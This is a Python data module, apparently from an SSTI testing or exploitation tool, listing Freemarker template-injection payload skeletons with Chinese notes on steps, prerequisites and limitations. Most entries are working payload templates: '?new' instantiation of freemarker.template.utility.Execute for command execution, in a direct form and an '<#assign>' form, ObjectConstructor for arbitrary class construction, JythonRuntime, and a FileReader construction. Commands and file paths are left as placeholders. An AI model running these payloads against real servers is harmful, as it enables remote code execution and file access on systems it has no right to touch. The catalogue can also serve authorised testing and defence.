"""Freemarker object-chain skeletons."""

from __future__ import annotations

from .base import chain

_NEW_PREREQ = "Configuration 未禁用 ?new / new_builtin_class_resolver 仍允许相关类"
_NEW_LIMIT = "newBuiltinClassResolver 可限制可实例化类；SaferResolver 或 ALLOWS_NOTHING 会阻断 ?new。"

CHAINS = (
    chain(
        id="freemarker-new-execute",
        engine="freemarker",
        name="Freemarker ?new Execute",
        category="rce",
        chain_skeleton='${"freemarker.template.utility.Execute"?new()("{CMD}")}',
        entry_object="freemarker.template.utility.Execute（?new 实例化）",
        steps=(
            "用 ?new 实例化 Execute 工具类",
            "以 {CMD} 作为 Execute 的命令参数占位",
            "实例化结果在模板求值时触发执行（具体行为取决于版本/配置）",
        ),
        engine_version="Freemarker 2.x",
        prerequisites=(_NEW_PREREQ, "Execute 类未被 TemplateClassResolver 阻断"),
        limitations=_NEW_LIMIT + " 仅骨架，不提供命令值；自动转义只影响输出，不影响工具类实例化。",
        placeholder_names=("CMD",),
        risk_note="?new 是核心向量；Configuration.setNewBuiltinClassResolver 等限制会决定可用性。",
    ),
    chain(
        id="freemarker-new-objectconstructor",
        engine="freemarker",
        name="Freemarker ?new ObjectConstructor",
        category="class_load",
        chain_skeleton='${"freemarker.template.utility.ObjectConstructor"?new()("{CLASS}", "{ARGS}")}',
        entry_object="freemarker.template.utility.ObjectConstructor（?new 实例化）",
        steps=(
            "用 ?new 创建 ObjectConstructor",
            "传入 {CLASS} 与 {ARGS} 构造任意类实例",
            "核对目标类构造器签名与 classpath 可用性",
        ),
        engine_version="Freemarker 2.x",
        prerequisites=(_NEW_PREREQ, "{CLASS} 在 classpath 且构造器签名匹配"),
        limitations=_NEW_LIMIT + " 实际可实例化类取决于 classpath、构造器签名与解析器白名单。",
        placeholder_names=("CLASS", "ARGS"),
        risk_note="ObjectConstructor 可用于类加载/实例化；依赖 ?new 未被禁与目标类可用。",
    ),
    chain(
        id="freemarker-new-jython",
        engine="freemarker",
        name="Freemarker ?new JythonRuntime",
        category="rce",
        chain_skeleton='${"freemarker.template.utility.JythonRuntime"?new()("{PYTHON_EXPR}")}',
        entry_object="freemarker.template.utility.JythonRuntime",
        steps=(
            "用 ?new 实例化 JythonRuntime",
            "传入 {PYTHON_EXPR} 作为 Python 表达式占位",
            "仅在 Jython 运行时存在于 classpath 时可能生效",
        ),
        engine_version="Freemarker 2.x；Jython 依赖",
        prerequisites=(_NEW_PREREQ, "Jython 运行时与相关类在 classpath", "JythonRuntime 工具类未被移除/限制"),
        limitations="高度依赖部署环境；多数现代部署不含 Jython，沙箱与类解析器也可能阻断。",
        placeholder_names=("PYTHON_EXPR",),
        risk_note="JythonRuntime 依赖 Jython 在 classpath；不保证目标存在该依赖。",
    ),
    chain(
        id="freemarker-assign-execute",
        engine="freemarker",
        name="Freemarker assign 后调用 Execute",
        category="rce",
        chain_skeleton='<#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("{CMD}") }',
        entry_object="Execute 实例（赋值到 ex）",
        steps=(
            "用 <#assign> 把 ?new Execute() 绑定到 ex",
            "通过 ex({CMD}) 调用实例",
            "核对输出与转义设置",
        ),
        engine_version="Freemarker 2.x",
        prerequisites=(_NEW_PREREQ, "assign 指令未被模板策略禁用"),
        limitations=_NEW_LIMIT + " assign 变量作用域（命名空间/全局）与版本有关。",
        placeholder_names=("CMD",),
        risk_note="与 new-execute 等价但改用 assign 绑定；同样依赖 ?new 可用。",
    ),
    chain(
        id="freemarker-file-read",
        engine="freemarker",
        name="Freemarker ObjectConstructor 构造 FileReader 占位",
        category="file_read",
        chain_skeleton='${"freemarker.template.utility.ObjectConstructor"?new()("java.io.FileReader", "{FILE}")}',
        entry_object="ObjectConstructor + java.io.FileReader",
        steps=(
            "用 ObjectConstructor 以 FileReader 与 {FILE} 构造流对象",
            "该骨架仅返回 Reader 实例；实际读取需要再调用读取方法或配合其他包装",
            "核对 FileReader 构造器与 classpath",
        ),
        engine_version="Freemarker 2.x",
        prerequisites=(_NEW_PREREQ, "java.io.FileReader 可用", "后续读取步骤需另行构造"),
        limitations="仅展示构造 Reader 的骨架，不等于直接读取文件内容；沙箱/类解析器限制 ?new。",
        placeholder_names=("FILE",),
        risk_note="文件读取骨架需补全读取调用；{FILE} 为用户占位，不代表自动读取。",
    ),
    chain(
        id="freemarker-sandbox-note",
        engine="freemarker",
        name="Freemarker ?new 与沙箱说明",
        category="sandbox_bypass",
        chain_skeleton="<#-- ?new 是核心对象实例化向量；Configuration.setNewBuiltinClassResolver / TemplateClassResolver 与 classpath 决定可达性；自动转义、object_wrapper 与模板加载器限制同样需核对 -->",
        entry_object="不适用（说明性条目）",
        steps=(
            "确认 Configuration 的 new_builtin_class_resolver 设置",
            "确认 TemplateClassResolver、classpath 与 auto_escape/object_wrapper 配置",
            "确认模板来源可信度与加载器限制",
        ),
        engine_version="Freemarker 2.x（各 2.x 小版本行为可能有差异）",
        prerequisites=("已取得 Configuration 级别限制信息", "已核对实际 Freemarker 小版本"),
        limitations="说明性条目，不含载荷；服务端的类解析器/沙箱配置比版本号更关键。",
        placeholder_names=(),
        risk_note="?new 是核心向量，Configuration 可限制；不要在未确认解析器配置时假定可利用。",
    ),
)

__all__ = ["CHAINS"]
